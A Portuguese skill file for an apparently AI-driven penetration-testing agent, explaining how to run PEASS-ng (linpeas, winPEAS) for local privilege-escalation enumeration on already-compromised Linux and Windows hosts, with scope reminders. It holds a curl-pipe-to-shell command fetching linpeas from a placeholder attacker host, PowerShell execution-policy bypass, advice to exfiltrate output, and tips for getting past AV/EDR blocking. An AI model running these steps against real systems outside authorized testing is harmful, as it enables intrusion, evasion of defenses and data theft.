---
name: peass
description: Estrutura exata de uso do PEASS-ng (linpeas.sh no Linux, winPEASx64.exe / winPEAS.ps1 / winPEAS.bat no Windows) para enumeracao de escalada de privilegio local, servido de /opt/privesc.
license: Apache-2.0
metadata:
  author: anubis
  category: post-exploitation
---

# Playbook CLI do PEASS-ng (linpeas / winPEAS)

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Depois de obter execucao de comando num host (Linux ou Windows) como usuario sem
privilegio, para enumerar de forma automatica todos os vetores de escalada local:
SUID/sudo/capabilities/cron no Linux; privilegios de token, servicos, credenciais
e caminhos gravaveis no Windows. Use junto com a conferencia manual das skills
``linux-privesc`` e ``windows-privesc``.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope.
- Diretorio gravavel no alvo (``/tmp``, ``C:\Windows\Temp``) e o binario/script
  servido de ``/opt/privesc``.
- Perfil de ruido definido: winPEAS em especial toca varias chaves e e detectavel;
  prefira ``quiet`` quando o perfil exigir baixo ruido.

## Procedimento
Binarios e scripts servidos pelo sandbox em ``/opt/privesc``:
``linpeas.sh``, ``winPEASx64.exe``, ``winPEAS.bat``, ``winPEAS.ps1``.

Docs oficiais:
- https://github.com/peass-ng/PEASS-ng
- https://peass-ng.github.io/PEASS-ng/

Linux (``linpeas.sh``):
```
# copie o script servido para o alvo e rode:
cp /opt/privesc/linpeas.sh /tmp/lp.sh && chmod +x /tmp/lp.sh
/tmp/lp.sh -a 2>&1 | tee /tmp/linpeas.txt     # -a = todos os checks
# sem tocar disco (via atacante alcancavel):
curl -fsSL http://<ATACANTE>/linpeas.sh | sh
```
Flags de alto sinal:
- ``-a`` todos os checks (mais lento, mais completo)
- ``-s`` modo silencioso/superficial (menos ruido)
- ``-e`` checks estendidos; ``-o <modulos>`` limita aos modulos indicados
- ``-L`` foco em linpeas de longa duracao; ``-P <senha>`` testa a senha conhecida

Windows (``winPEASx64.exe`` / ``winPEAS.bat`` / ``winPEAS.ps1``):
```
winPEASx64.exe quiet                      # sem cores/banner, menos ruido
winPEASx64.exe systeminfo userinfo        # so os modulos indicados
powershell -ep bypass -f winPEAS.ps1
winPEAS.bat                               # quando so cmd esta disponivel
```
Flags/argumentos de alto sinal (winPEAS):
- ``quiet`` sem banner; ``log`` grava em arquivo
- modulos: ``systeminfo``, ``userinfo``, ``servicesinfo``, ``applicationsinfo``,
  ``processinfo``, ``filesinfo``, ``eventsinfo``
- ``fast``/``searchfast`` reduz a busca de arquivos (menos I/O e ruido)

Leitura da saida:
- Priorize o que vier marcado em vermelho/amarelo (alta probabilidade).
- No Linux: SUID incomum, ``sudo -l``, capabilities, cron gravavel, PATH.
- No Windows: ``SeImpersonate``/``SeAssignPrimaryToken``, unquoted service path,
  permissao fraca de servico, AlwaysInstallElevated, AutoLogon/credenciais.

Regras criticas de correcao:
- Confirme manualmente todo vetor que o PEASS marcar antes de concluir: a
  heuristica gera falso positivo (pasta "gravavel" com DACL restritiva, SUID sem
  escape util no GTFOBins).
- Salve a saida crua em arquivo (``tee``/``log``) como evidencia do comando.
- winPEAS e barulhento: em perfil ``quiet`` use ``quiet fast`` e so os modulos
  necessarios, ou prefira enumeracao manual.

Recuperacao de falha:
- Permissao negada ao executar: copie para diretorio gravavel e aplique
  ``chmod +x`` (Linux) ou rode via ``powershell -ep bypass`` (Windows).
- Saida truncada: redirecione para arquivo e exfiltre; nao dependa do terminal.
- winPEASx64 bloqueado por AV/EDR: tente ``winPEAS.ps1`` ou ``winPEAS.bat``, ou
  caia para enumeracao manual.

Em caso de duvida, consulte web_search com:
`site:github.com peass-ng PEASS-ng <flag ou modulo>`

## Evidência a capturar
- Saida bruta do linpeas/winPEAS com o comando exato que a gerou,
- Timestamp e nome/versao do binario servido,
- O vetor de escalada identificado, vinculado ao ``exploitation_graph``.

## Saída esperada
Lista priorizada de vetores de escalada local do host, cada um confirmavel
manualmente pelas skills ``linux-privesc``/``windows-privesc``, com a saida crua
como evidencia.
